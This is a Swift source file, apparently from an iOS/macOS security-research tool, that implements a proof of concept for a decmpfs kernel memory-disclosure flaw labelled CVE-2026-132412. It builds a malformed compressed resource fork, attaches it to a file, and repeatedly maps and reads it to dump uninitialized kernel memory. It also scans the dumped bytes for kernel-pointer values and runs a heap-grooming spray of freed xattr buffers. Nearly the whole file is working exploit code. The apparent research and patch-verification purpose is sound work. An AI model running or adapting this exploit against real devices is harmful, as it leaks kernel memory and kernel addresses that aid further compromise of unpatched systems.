/**
 * [INPUT]: Darwin only (open/read/mmap/madvise/msync/setxattr/chflags);
 *          Foundation (FileManager, Data, Date) for the journal and the
 *          artifact directory; DecmpfsSweep.classify for 8-byte value buckets.
 *          No private framework, no other project symbol.
 * [OUTPUT]: MissedSpot.run(args:) — the `missed` builtin. It builds the
 *           CVE-2026-132412 vector in-container (type-10 resource fork,
 *           chunk 0 = 0xCC + 0xAA x 16, chunk 1 = 0xCC + 0xBB x 65536,
 *           uncompressed_size 131072), attaches it with the validated recipe,
 *           then drives the published disclosure path: read() gate ->
 *           mmap(MAP_SHARED) -> madvise(MADV_WILLNEED) -> copy [16, 65536) ->
 *           msync(MS_INVALIDATE). `full` and `single` are the no-hole and
 *           correctly-zeroed controls; `spray` frees 64 KiB marker-filled xattr
 *           buffers before each decode to attribute recycled bytes to this
 *           process. Raw dumps land in Documents/missed_spot, journal in
 *           Documents/missed_spot.log.
 * [POS]: decmpfs lane, sibling of DecmpfsSweep.swift (CVE-2026-113910) and the
 *        later, broader defect in the same kext: per-chunk decompressed size is
 *        never validated, so decmpfs zeroes [did_read, rounded_uplSize) and
 *        leaves a short first chunk's span uninitialized. Read-only: every value
 *        is classified, never dereferenced. Evidence and verdict:
 *        results/cve_2026_132412_24A446_2026-12-15/REPORT.md.
 */
import Foundation
import Darwin

// Published write-up: "Missed a Spot" (willenborg.dev/blog/missed-a-spot,
// 2026-12-14). Fixed in 27.2 by validating each chunk's output against the
// expected size (64 KiB non-terminal, requested + skip terminal), EINVAL.

enum MissedSpot {

    static let chunk = 65536
    static let size = 2 * chunk
    static let holeStart = 16
    static let holeLen = chunk - holeStart      // 65520

    // MARK: journal

    final class Log {
        var lines: [String] = []
        let fileURL: URL
        init() {
            let docs = FileManager.default
                .urls(for: .documentDirectory, in: .userDomainMask)[0]
            fileURL = docs.appendingPathComponent("missed_spot.log")
        }
        func append(_ s: String) {
            lines.append(s)
            NSLog("[MISSEDSPOT] %@", s)
            let stamped = String(format: "%.3f %@\n", Date().timeIntervalSince1970, s)
            if let fh = FileHandle(forWritingAtPath: fileURL.path) {
                defer { try? fh.close() }
                fh.seekToEndOfFile()
                fh.write(stamped.data(using: .utf8)!)
                fh.synchronizeFile()
            } else {
                try? stamped.write(toFile: fileURL.path, atomically: true, encoding: .utf8)
            }
        }
    }

    // MARK: payload construction (byte-identical to the published PoC)

    /// com.apple.decmpfs header: magic 0x636d7066 ("fpmc" bytes), type,
    /// uncompressed_size (u32 LE), 4 reserved bytes.
    static func header(type: UInt8, uncompressedSize: UInt32) -> Data {
        var d = Data([0x66, 0x70, 0x6D, 0x63, type, 0, 0, 0])
        var le = uncompressedSize.littleEndian
        withUnsafeBytes(of: &le) { d.append(contentsOf: $0) }
        d.append(contentsOf: [0, 0, 0, 0])
        return d
    }

    /// com.apple.ResourceFork: (n+1) u32 LE offsets (first = table size,
    /// rest = cumulative end of each chunk), then each chunk as 0xCC + data.
    static func rsrc(chunks: [Data]) -> Data {
        let tableSize = (chunks.count + 1) * 4
        var offsets: [UInt32] = [UInt32(tableSize)]
        var body = Data()
        var cur = UInt32(tableSize)
        for c in chunks {
            let framed = Data([0xCC]) + c
            body.append(framed)
            cur += UInt32(framed.count)
            offsets.append(cur)
        }
        var out = Data()
        for o in offsets {
            var le = o.littleEndian
            withUnsafeBytes(of: &le) { out.append(contentsOf: $0) }
        }
        out.append(body)
        return out
    }

    struct Vector {
        let mode: String
        let decmpfs: Data
        let rfork: Data
        let hole: Range<Int>      // expected uninitialized span, if any
        let note: String
    }

    static func vectors() -> [Vector] {
        let aa16 = Data(repeating: 0xAA, count: 16)
        let aaFull = Data(repeating: 0xAA, count: chunk)
        let bbFull = Data(repeating: 0xBB, count: chunk)
        return [
            Vector(mode: "leak",
                   decmpfs: header(type: 10, uncompressedSize: UInt32(size)),
                   rfork: rsrc(chunks: [aa16, bbFull]),
                   hole: holeStart..<chunk,
                   note: "published vector: chunk0 decodes to 16 B, chunk1 to 64 KiB"),
            Vector(mode: "full",
                   decmpfs: header(type: 10, uncompressedSize: UInt32(size)),
                   rfork: rsrc(chunks: [aaFull, bbFull]),
                   hole: 0..<0,
                   note: "control: both chunks full, did_read == rounded_uplSize"),
            Vector(mode: "single",
                   decmpfs: header(type: 10, uncompressedSize: UInt32(chunk)),
                   rfork: rsrc(chunks: [aa16]),
                   hole: holeStart..<chunk,
                   note: "control: single short chunk, memset covers the hole"),
        ]
    }

    // MARK: attach (validated recipe from DecmpfsSweep)

    static func setXattr(_ path: String, name: String, value: Data) -> Int32 {
        return value.withUnsafeBytes { raw -> Int32 in
            guard let base = raw.baseAddress else { return -1 }
            return setxattr(path, name, base, value.count, 0, XATTR_NOFOLLOW)
        }
    }

    static func attach(path: String, v: Vector, log: Log) -> Bool {
        try? FileManager.default.removeItem(atPath: path)
        guard FileManager.default.createFile(atPath: path, contents: Data()) else {
            log.append("  attach: create failed [O]")
            return false
        }
        let r = setXattr(path, name: "com.apple.ResourceFork", value: v.rfork)
        if r != 0 {
            log.append("  attach: rfork setxattr errno \(r) [O]")
            return false
        }
        let r2 = setXattr(path, name: "com.apple.decmpfs", value: v.decmpfs)
        if r2 != 0 {
            log.append("  attach: decmpfs setxattr errno \(r2) [O]")
            return false
        }
        let cf = chflags(path, UInt32(UF_COMPRESSED))
        if cf != 0 {
            log.append("  attach: chflags errno \(errno) [O]")
            return false
        }
        return true
    }

    // MARK: analysis

    /// Classify one 64 KiB-class window. Returns (summary, foreign run list).
    static func analyze(_ d: Data, fill: UInt8) -> (String, [String]) {
        guard !d.isEmpty else { return ("empty", []) }
        var aa = 0, zero = 0, other = 0
        var kern: [String] = []
        var foreignRuns: [String] = []
        var runStart = -1
        for (i, b) in d.enumerated() {
            if b == fill || b == 0x00 {
                if runStart >= 0 { runStart = -1 }
            } else {
                other += 1
                if runStart < 0 { runStart = i }
            }
            if b == fill { aa += 1 }
            if b == 0x00 { zero += 1 }
            if i % 8 == 7, runStart >= 0, i - runStart >= 8, foreignRuns.count < 6 {
                foreignRuns.append("+0x\(String(runStart, radix: 16))..+0x\(String(i + 1, radix: 16))")
                runStart = -1
            }
        }
        if runStart >= 0, d.count - runStart >= 8, foreignRuns.count < 6 {
            foreignRuns.append("+0x\(String(runStart, radix: 16))..end")
        }
        if d.count >= 8 {
            var off = 0
            while off + 8 <= d.count {
                let val = d.withUnsafeBytes {
                    $0.loadUnaligned(fromByteOffset: off, as: UInt64.self)
                }
                let b = DecmpfsSweep.classify(val)
                if b.hasPrefix("kernel"), kern.count < 6 {
                    kern.append(String(format: "+0x%04x=0x%016llx", off, val))
                }
                off += 8
            }
        }
        var s = "fill(0x\(String(fill, radix: 16)))=\(aa) zero=\(zero) other=\(other)"
        if !kern.isEmpty { s += " KERNEL_QWORDS: " + kern.joined(separator: " ") }
        return (s, foreignRuns)
    }

    static func fnv(_ d: Data) -> String {
        var h: UInt64 = 0xcbf2_9ce4_8422_2325
        for b in d { h = (h ^ UInt64(b)) &* 0x100_0000_01b3 }
        return String(format: "%016llx", h)
    }

    // MARK: the probe

    static func probe(_ v: Vector, loops: Int, log: Log, spray: Bool = false) -> String {
        var out = "--- \(v.mode): \(v.note)\n"
        let dir = FileManager.default
            .urls(for: .documentDirectory, in: .userDomainMask)[0]
            .appendingPathComponent("missed_spot")
        try? FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        let path = FileManager.default.temporaryDirectory
            .appendingPathComponent("missed_\(v.mode)").path
        defer { try? FileManager.default.removeItem(atPath: path) }

        guard attach(path: path, v: v, log: log) else {
            return out + "  attach failed [O]\n"
        }

        // stat: uncompressed size must be advertised before decompression
        let attrs = try? FileManager.default.attributesOfItem(atPath: path)
        let st = (attrs?[FileAttributeKey.size] as? Int) ?? -1
        var usize = 0
        if v.decmpfs.count >= 12 {
            usize = Int(v.decmpfs[8]) | Int(v.decmpfs[9]) << 8
                | Int(v.decmpfs[10]) << 16 | Int(v.decmpfs[11]) << 24
        }
        out += "  stat size=\(st) header_uncompressed_size=\(usize)\n"

        // ---- read() gate: the blog's patched-detection point
        let fd = open(path, O_RDONLY)
        guard fd >= 0 else { return out + "  open failed errno \(errno) [O]\n" }
        var gate = [UInt8](repeating: 0, count: size)
        let got = read(fd, &gate, size)
        let gateErrno = errno
        if got <= 0 {
            out += "  read() gate: got=\(got) errno=\(gateErrno) (\(String(cString: strerror(gateErrno))))\n"
            out += "  VERDICT: kernel refused the chunk (patched: EINVAL / 0 bytes) [O]\n"
            close(fd)
            log.append("missed \(v.mode): read gate got=\(got) errno=\(gateErrno) -> PATCHED [O]")
            return out
        }
        let gateData = Data(gate.prefix(got))
        try? gateData.write(to: dir.appendingPathComponent("\(v.mode)_read.bin"))
        let (gs, gruns) = analyze(gateData, fill: 0xAA)
        out += "  read() gate: got=\(got)B (expected \(size)) -> decompression engaged [O]\n"
        out += "    \(gs)\n"
        if !gruns.isEmpty { out += "    foreign_runs: \(gruns.joined(separator: " "))\n" }

        // ---- mmap loop: sustained disclosure at 16 KiB-page granularity
        guard let base = mmap(nil, size, PROT_READ, MAP_SHARED, fd, 0),
              base != MAP_FAILED else {
            out += "  mmap failed errno \(errno) [O]\n"
            close(fd)
            return out
        }
        defer { munmap(base, size); close(fd) }

        var loopHashes: [String] = []
        var leakedTotal = 0
        var markerHitsTotal = 0
        for k in 1...loops {
            // optional: leave freed 64 KiB kernel buffers just behind the decode
            var marker: UInt8 = 0
            if spray {
                marker = UInt8(0x40 &+ UInt8(k % 15))
                sprayFreedBuffers(marker: marker, count: 24, size: chunk)
            }
            // both chunks must be faulted in one request
            let wr = madvise(base, size, MADV_WILLNEED)
            var hole = Data(count: v.hole.count)
            if v.hole.count > 0 {
                hole.withUnsafeMutableBytes { dst in
                    guard let p = dst.baseAddress else { return }
                    memcpy(p, base.advanced(by: v.hole.lowerBound), v.hole.count)
                }
            }
            let h = fnv(hole)
            loopHashes.append(h)
            if !hole.isEmpty {
                try? hole.write(to: dir.appendingPathComponent("\(v.mode)_hole_r\(k).bin"))
            }
            let (hs, hruns) = analyze(hole, fill: 0xAA)
            // count bytes that are neither the authored fill nor zero
            var foreign = 0
            for b in hole where b != 0xAA && b != 0x00 { foreign += 1 }
            leakedTotal += foreign
            var markerHits = 0
            if spray && !hole.isEmpty {
                for b in hole where b == marker { markerHits += 1 }
                markerHitsTotal += markerHits
            }
            out += "  loop \(k): madvise=\(wr) hole=\(hole.count)B fnv=\(h) \(hs)"
            if spray { out += " marker=0x\(String(marker, radix: 16)) hits=\(markerHits)" }
            if foreign > 0 { out += " FOREIGN=\(foreign)" }
            out += "\n"
            if !hruns.isEmpty { out += "    runs: \(hruns.joined(separator: " "))\n" }
            // evict the page cache so the next loop decodes again
            let ms = msync(base, size, MS_INVALIDATE)
            if ms != 0 { out += "    msync(MS_INVALIDATE) errno=\(errno) [O]\n" }
        }
        let distinct = Set(loopHashes).count
        out += "  loops=\(loops) distinct_hole_hashes=\(distinct) foreign_bytes_total=\(leakedTotal)\n"
        if spray {
            out += "  spray: marker bytes found in the hole across loops = \(markerHitsTotal)\n"
            out += markerHitsTotal > 0
                ? "  VERDICT: hole recycled THIS process's freed kernel buffers [O]\n"
                : "  VERDICT: no marker hit; hole came from memory we did not own [O]\n"
        }
        if distinct > 1 {
            out += "  VERDICT: hole content CHANGES between decodes -> recycled memory [O]\n"
        } else if leakedTotal == 0 {
            out += "  VERDICT: hole stayed at the authored fill/zero -> no disclosure observed [O]\n"
        } else {
            out += "  VERDICT: stable foreign content in hole -> single recycle, no rotation [O]\n"
        }
        log.append("missed \(v.mode): loops=\(loops) distinct=\(distinct) foreign=\(leakedTotal) [O]")
        return out
    }

    // MARK: spray arm — is the recycled memory OURS?

    /// Creates `count` files, attaches a `size`-byte xattr value filled with
    /// `marker` to each, then unlinks them. Unlinking frees the kernel copy of
    /// every xattr value, leaving the zone with free buffers of this size and
    /// fill. The next decode may recycle one of them into the disclosure slot.
    static func sprayFreedBuffers(marker: UInt8, count: Int, size: Int) {
        let tmp = FileManager.default.temporaryDirectory
        let payload = Data(repeating: marker, count: size)
        for i in 0..<count {
            let p = tmp.appendingPathComponent("ms_spray_\(i)").path
            try? FileManager.default.removeItem(atPath: p)
            guard FileManager.default.createFile(atPath: p, contents: Data([0x41])) else { continue }
            _ = setXattr(p, name: "com.apple.groom.\(i)", value: payload)
            try? FileManager.default.removeItem(atPath: p)
        }
    }

    // MARK: entry point

    /// `missed [loops] [mode...]` — default: 8 loops, all three vectors.
    static func run(args: [String]) -> String {
        let loops = max(1, min(Int(args.first ?? "") ?? 8, 64))
        let want = args.count > 1 ? Array(args.dropFirst()) : ["leak", "full", "single"]
        let log = Log()
        var out = "missed: CVE-2026-132412 — decmpfs short-chunk disclosure (read-only)\n"
        out += "missed: loops=\(loops) modes=\(want.joined(separator: ","))\n"
        out += "missed: ubc page = 0x4000, upl request must cover both chunks (madvise WILLNEED)\n"
        log.append("=== missed start loops=\(loops) modes=\(want.joined(separator: ",")) ===")
        if want.contains("spray") {
            out += probe(vectors()[0], loops: loops, log: log, spray: true)
        }
        for v in vectors() where want.contains(v.mode) && v.mode != "spray" {
            out += probe(v, loops: loops, log: log)
        }
        out += "missed: artifacts in Documents/missed_spot/ (*_read.bin, *_hole_r*.bin)\n"
        log.append("=== missed end ===")
        return out
    }
}
